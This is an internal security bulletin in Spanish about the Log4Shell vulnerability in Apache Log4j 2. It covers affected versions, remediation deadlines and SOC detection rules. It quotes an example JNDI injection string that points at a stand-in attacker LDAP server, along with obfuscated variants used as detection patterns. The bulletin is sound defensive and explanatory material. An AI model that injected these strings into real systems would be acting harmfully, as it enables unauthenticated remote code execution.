# Boletín de seguridad interno BS-2021-047

**Asunto:** Vulnerabilidad crítica de ejecución remota de código en Apache Log4j 2 (CVE-2021-44228, conocida como «Log4Shell»)
**Fecha de emisión:** 10 de diciembre de 2021
**Última revisión:** 18 de diciembre de 2021
**Distribución:** equipos de sistemas, desarrollo, SOC y responsables de servicio
**Clasificación:** uso interno

## 1. Resumen de la vulnerabilidad

El 9 de diciembre de 2021 se publicó una vulnerabilidad en la biblioteca de registro Apache Log4j 2, ampliamente usada en aplicaciones Java. La vulnerabilidad recibió el identificador CVE-2021-44228 y una puntuación CVSS v3.1 de 10.0, la máxima posible. Su severidad es crítica.

El fallo reside en la funcionalidad de sustitución de búsquedas JNDI (Java Naming and Directory Interface). Cuando la aplicación registra una cadena controlada por un atacante que contiene una expresión del tipo `${jndi:ldap://servidor-atacante/recurso}`, Log4j resuelve la expresión, contacta con el servidor indicado y puede cargar y ejecutar una clase Java remota. El resultado es la ejecución remota de código sin autenticación, con los privilegios del proceso que ejecuta la aplicación.

El vector de explotación es trivial: basta con que cualquier campo que acabe en un registro —una cabecera User-Agent, un nombre de usuario en un formulario de inicio de sesión, un parámetro de búsqueda o el asunto de un correo procesado por un sistema— contenga la cadena maliciosa. No se requiere interacción del usuario.

## 2. Versiones afectadas y corregidas

- **Afectadas:** Apache Log4j desde la versión 2.0-beta9 hasta la 2.14.1, ambas incluidas.
- **Primera corrección:** la versión 2.15.0 deshabilita por defecto el comportamiento vulnerable.
- **Correcciones posteriores:** el 14 de diciembre se publicó CVE-2021-45046, que afecta a la 2.15.0 en configuraciones no predeterminadas; se corrige en la 2.16.0, que elimina por completo el soporte de búsquedas de mensajes y deshabilita JNDI por defecto. Su puntuación CVSS se elevó posteriormente a 9.0. El 18 de diciembre se publicó CVE-2021-45105, una denegación de servicio por recursión incontrolada con CVSS 7.5, corregida en la 2.17.0.
- **No afectadas:** la rama Log4j 1.x no es vulnerable a CVE-2021-44228, pero está fuera de soporte desde 2015 y tiene vulnerabilidades propias, por lo que también debe planificarse su sustitución.

La versión objetivo de esta organización es la **2.17.0 o superior**.

## 3. Situación de explotación

Se ha observado explotación activa en internet desde el 1 de diciembre de 2021, antes de la publicación oficial. Los escaneos masivos comenzaron pocas horas después del anuncio. Las cargas observadas incluyen mineros de criptomonedas, despliegue de balizas de Cobalt Strike, incorporación a botnets y, en los días posteriores, accesos iniciales vendidos a operadores de ransomware.

La agencia estadounidense CISA añadió CVE-2021-44228 a su catálogo de vulnerabilidades explotadas conocidas (KEV) el 10 de diciembre de 2021.

## 4. Impacto en la organización

El inventario preliminar identifica tres grupos de activos:

- **Grupo A — expuestos a internet:** portal de clientes, pasarela de API y servidor de correo con filtrado Java. Prioridad máxima.
- **Grupo B — internos con datos sensibles:** aplicación de recursos humanos, ERP y plataforma de análisis de registros.
- **Grupo C — productos de terceros:** dispositivos y aplicaciones de proveedores que incorporan Log4j de forma embebida, cuyo estado depende de los avisos de cada fabricante.

Una aplicación puede ser vulnerable aunque no declare Log4j como dependencia directa: la biblioteca suele llegar como dependencia transitiva o empaquetada dentro de ficheros JAR, WAR o EAR anidados.

## 5. Medidas obligatorias y plazos

1. **Inventario (24 horas):** cada responsable de servicio confirmará si sus aplicaciones incluyen `log4j-core` en las versiones afectadas. Se buscarán ficheros `log4j-core-*.jar` y la clase `JndiLookup.class` dentro de los paquetes, incluidos los anidados.
2. **Actualización del grupo A (48 horas):** actualización a Log4j 2.17.0. Si no es posible en plazo, se aplicará como medida temporal la eliminación de la clase `JndiLookup` del classpath:
   `zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class`
3. **Actualización de los grupos B y C (7 días):** actualización o aplicación del parche del fabricante. Los productos de terceros sin parche se aislarán de internet.
4. **Mitigaciones descartadas:** la propiedad `log4j2.formatMsgNoLookups=true` y la variable `LOG4J_FORMAT_MSG_NO_LOOKUPS` **no** se consideran suficientes, porque no protegen frente a todos los vectores, como se demostró con CVE-2021-45046.

## 6. Detección

El SOC ha desplegado las siguientes reglas:

- Búsqueda en registros de servidores web, proxies y WAF de patrones `${jndi:`, incluidas variantes ofuscadas como `${${lower:j}ndi:` o `${${::-j}${::-n}${::-d}${::-i}:`.
- Alerta ante conexiones salientes LDAP (puerto 389 y 636), RMI (1099) y DNS anómalas desde servidores de aplicación, que normalmente no deberían iniciarlas.
- Reglas específicas en el WAF para bloquear las cadenas conocidas en cabeceras y parámetros, entendidas como capa adicional y no como sustituto de la actualización.

Ante cualquier coincidencia, el equipo de respuesta tratará el servidor como potencialmente comprometido: aislamiento, adquisición de evidencias y revisión de persistencia, ya que la actualización posterior no elimina un compromiso previo.

## 7. Contacto

Las dudas sobre este boletín se dirigirán al buzón del equipo de respuesta a incidentes. El estado de cada activo se actualizará diariamente en el registro de seguimiento hasta el cierre de la incidencia.
